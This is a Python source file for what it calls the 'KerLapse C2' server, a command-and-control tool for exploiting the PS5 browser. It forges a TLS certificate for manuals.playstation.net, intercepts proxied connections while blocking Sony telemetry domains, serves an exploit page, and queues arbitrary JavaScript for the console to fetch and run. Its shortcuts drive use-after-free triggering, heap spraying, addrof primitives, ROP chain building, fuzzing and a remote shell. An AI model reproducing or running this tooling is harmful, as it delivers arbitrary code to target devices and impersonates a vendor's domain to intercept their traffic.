import http.server, ssl, threading, os, sys, re, json

CURRENT_COMMAND = "NONE"
PORT = 8080
HTML_FILE = "/mnt/kerlapse/diagnose.html"
HTML_FALLBACK = "/mnt/kerlapse/Kerlapse_beta3.html"

BLOCKED_DOMAINS = [
    "telemetry-console.api.playstation.com",
    "smetrics.aem.playstation.com",
    "region1.google-analytics.com",
    "www.googletagmanager.com",
    "clarity.ms",
    "ps5.np.playstation.net",
    "google-analytics.com"
]

# --- SSL Setup ---
if not os.path.exists("/mnt/kerlapse/cert.pem"):
    os.system('openssl req -x509 -newkey rsa:2048 -keyout /mnt/kerlapse/key.pem -out /mnt/kerlapse/cert.pem -days 365 -nodes -subj "/CN=manuals.playstation.net" 2>/dev/null')

SSL_CTX = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
SSL_CTX.load_cert_chain(certfile="/mnt/kerlapse/cert.pem", keyfile="/mnt/kerlapse/key.pem")

# --- Command Shortcuts ---
SHORTCUTS = {
    # === NEW: Diagnose-Module (diagnose.html) ===
    "m1": "runModule1()",
    "m2": "runModule2()",
    "m3": "runModule3()",
    "m4": "runModule4()",
    "m5": "runModule5()",
    
    # === NEW: CVE Scanner ===
    "cve all": "runAllCVETests()",
    "cve clear": "clearCVEResults()",
    
    # === NEW: Exploit Toolkit ===
    "gadgets": "runGadgetSearch()",
    "fuzz": "runFuzzer()",
    "fuzz stop": "stopFuzzer()",
    "addrof": "loadAddrofTemplates()",
    "vtable": "loadVTableTargets()",
    "syscall": "loadSyscallTargets()",
    "rop": "buildRopChain()",
    "rop reset": "resetRop()",
    
    # === NEW: Report & History ===
    "report": "downloadReport()",
    "history": "showHistory()",
    "history clear": "clearHistory()",
    
    # === NEW: Shell & WebSocket ===
    "shell on": "toggleShell()",
    "shell off": "toggleShell()",
    "ws on": "wsConnect()",
    "ws off": "wsDisconnect()",
    "eval": "runManualEval()",
    
    # === OLD: Canvas UAF (Kerlapse_beta3.html) ===
    "uaf": "trigger_uaf_real()",
    "spray": "verify_spray_50()",
    "verify": "verifyRealUAF()",
    "post": "verify_post_read()",
    "pre": "verify_pre_read()",
    "leak": "stateStackLeak()",
    "scan": "scanVisible()",
    "write": "writeProbe()",
    "webgl": "webgl_probe()",
    "webgl diag": "webgl_diag()",
    "victimIdx": "victimIdx()",
    "alias exists": "alias_exists()",
    "spray len": "spray_len()",
    
    # === Diagnose Queries ===
    "result": "window.__diagnose_results",
    "alias": "window.__diagnose_alias",
    "ua": "navigator.userAgent",
    "api": "window.__diagnose_results.api",
    "memory": "window.__diagnose_results.memory",
    "gc": "window.__diagnose_results.gc",
    "getter": "window.__diagnose_results.getterRuns",
    "slot": "window.__diagnose_results.slot",
    "cveresults": "window.__diagnose_results.cveResults",
    "webkit": "window.__diagnose_results.webkitVersion",
}

def expand_command(cmd):
    """Konvertiert Shortcuts und JSON-Befehle in Raw-JS."""
    cmd = cmd.strip()
    
    # 1. Shortcut?
    if cmd in SHORTCUTS:
        return SHORTCUTS[cmd]
    
    # 2. "cve CVE-XXXX-XXXXX"
    m = re.match(r"^cve\s+(CVE-\d{4}-\d+)$", cmd, re.IGNORECASE)
    if m:
        return f"runSingleCVE('{m.group(1).upper()}')"
    
    # 3. "eval <expr>"
    if cmd.startswith("eval "):
        expr = cmd[5:].strip()
        return f"eval({json.dumps(expr)})"
    
    # 4. JSON {fn: ..., args: ...} → JS-Call (Kerlapse_beta3.html Compat + Raw)
    if cmd.startswith("{"):
        try:
            obj = json.loads(cmd)
            if isinstance(obj, dict) and "fn" in obj:
                fn = obj["fn"]
                args = obj.get("args", [])
                args_str = ",".join(json.dumps(a) for a in args)
                return (f"(window.Registry && typeof window.Registry.{fn}==='function' "
                        f"? window.Registry.{fn}({args_str}) "
                        f": (typeof {fn}==='function' ? {fn}({args_str}) "
                        f": 'ERR: {fn} not found'))")
        except Exception:
            pass
        return cmd
    
    # 5. Raw JS - passthrough
    return cmd

class C2Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def log_message(self, format, *args):
        pass

    def do_GET(self):
        global CURRENT_COMMAND
        try:
            if self.path == '/get_command':
                self.send_response(200)
                self.send_header('Content-Type', 'text/plain')
                self.send_header('Content-Length', str(len(CURRENT_COMMAND)))
                self.end_headers()
                self.wfile.write(CURRENT_COMMAND.encode())
                if CURRENT_COMMAND != "NONE":
                    print(f"\n[>] Befehl an PS5 gesendet: {CURRENT_COMMAND[:100]}")
                    CURRENT_COMMAND = "NONE"
            else:
                # HTML ausliefern (default + fallback)
                html_path = HTML_FILE if os.path.exists(HTML_FILE) else HTML_FALLBACK
                with open(html_path, 'rb') as f:
                    content = f.read()
                self.send_response(200)
                self.send_header('Content-Type', 'text/html')
                self.send_header('Content-Length', str(len(content)))
                self.end_headers()
                self.wfile.write(content)
                print(f"\n[*] PS5 hat Payload geladen ({len(content)} bytes) — {os.path.basename(html_path)}")
        except Exception as e:
            print(f"\n[!] GET ERR: {e}")

    def do_POST(self):
        try:
            if self.path == '/send_result':
                content_length = int(self.headers.get('Content-Length', 0))
                post_data = self.rfile.read(content_length).decode()
                print(f"\n[PS5 OUTPUT] {post_data}\n")
                self.send_response(200)
                self.send_header('Content-Length', '2')
                self.end_headers()
                self.wfile.write(b"OK")
        except Exception:
            pass

    def do_CONNECT(self):
        host = self.path.split(':')[0].lower()
        if any(b in host for b in BLOCKED_DOMAINS):
            self.send_error(403, "Blocked")
            return
        self.send_response(200, "Connection Established")
        self.end_headers()
        try:
            ssl_sock = SSL_CTX.wrap_socket(self.connection, server_side=True)
            self.connection = ssl_sock
            self.rfile = ssl_sock.makefile('rb', self.rbufsize)
            self.wfile = ssl_sock.makefile('wb', self.wbufsize)
            self.handle_one_request()
        except Exception:
            pass
        finally:
            self.close_connection = True

def console():
    global CURRENT_COMMAND
    print("\n" + "="*64)
    print("  CL2.0 Shell bereit. — KerLapse C2 (diagnose.html + Kerlapse_beta3)")
    print("="*64)
    print("  DIAGNOSE-MODULE:")
    print("    m1 / m2 / m3 / m4 / m5          → runModule1-5")
    print()
    print("  CVE SCANNER:")
    print("    cve all                         → Alle 24 CVEs scannen")
    print("    cve CVE-2026-43720              → Einzelnen CVE testen")
    print("    cve clear                       → CVE-Ergebnisse leeren")
    print()
    print("  EXPLOIT TOOLKIT:")
    print("    gadgets                         → Gadget-Suche")
    print("    fuzz / fuzz stop                → Fuzzer start/stop")
    print("    addrof / vtable / syscall       → Exploit-Templates")
    print("    rop / rop reset                 → ROP-Builder")
    print()
    print("  REPORT & SHELL:")
    print("    report / history / history clear")
    print("    shell on / shell off            → Remote-Shell toggle")
    print("    ws on / ws off                  → WebSocket toggle")
    print()
    print("  OLD CANVAS UAF (Kerlapse_beta3.html):")
    print("    uaf / spray / verify / post / pre")
    print("    leak / scan / write")
    print("    webgl / webgl diag")
    print("    victimIdx / alias exists / spray len")
    print()
    print("  DIAGNOSE-QUERIES (JSON-Output):")
    print("    result / alias / ua")
    print("    api / memory / gc / getter / slot / cveresults / webkit")
    print()
    print("  FREE-FORM:")
    print("    eval <expr>                     → Inline JS eval")
    print("    <raw JS>                        → Direkt ausführen")
    print("    {json}                          → JSON auto-convert")
    print("    help                            → diese Hilfe")
    print()
    print("  ⚠ WICHTIG:")
    print("    Auf PS5 muss 'Shell starten' geklickt sein,")
    print("    ODER URL mit ?autoshell=1 laden:")
    print("      https://<IP>:8080/?autoshell=1")
    print("="*64)
    while True:
        try:
            cmd = input("C2> ").strip()
            if not cmd:
                continue
            if cmd in ("help", "?", "h"):
                print("Shortcuts: m1-m5, cve all, cve CVE-xxxx, cve clear, gadgets, fuzz, addrof, vtable, syscall, rop, report, history, shell on/off, ws on/off, uaf, spray, verify, post, leak, scan, write, result, alias, ua, eval <expr>")
                print("Free-form: raw JS, {json} auto-convert")
                continue
            expanded = expand_command(cmd)
            CURRENT_COMMAND = expanded
            if expanded != cmd:
                print(f"[*] '{cmd}' → '{expanded}'")
            print(f"[*] '{expanded}' in Warteschlange.")
        except (KeyboardInterrupt, EOFError):
            print("\n[!] Console beendet.")
            break
        except Exception:
            pass

class ThreadedHTTPServer(http.server.ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True

if __name__ == '__main__':
    sys.stderr = open(os.devnull, 'w')
    if not os.path.exists(HTML_FILE):
        if os.path.exists(HTML_FALLBACK):
            print(f"[!] WARN: {HTML_FILE} nicht gefunden. Fallback auf {HTML_FALLBACK}")
            HTML_FILE = HTML_FALLBACK
        else:
            print(f"[!] FATAL: Kein HTML-File gefunden ({HTML_FILE} oder {HTML_FALLBACK})")
            sys.exit(1)
    else:
        print(f"[*] HTML_FILE: {HTML_FILE} ({os.path.getsize(HTML_FILE)} bytes)")
    server = ThreadedHTTPServer(('0.0.0.0', PORT), C2Handler)
    threading.Thread(target=console, daemon=True).start()
    print(f"[*] C2 Server lauscht auf Port {PORT}.")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\nServer gestoppt.")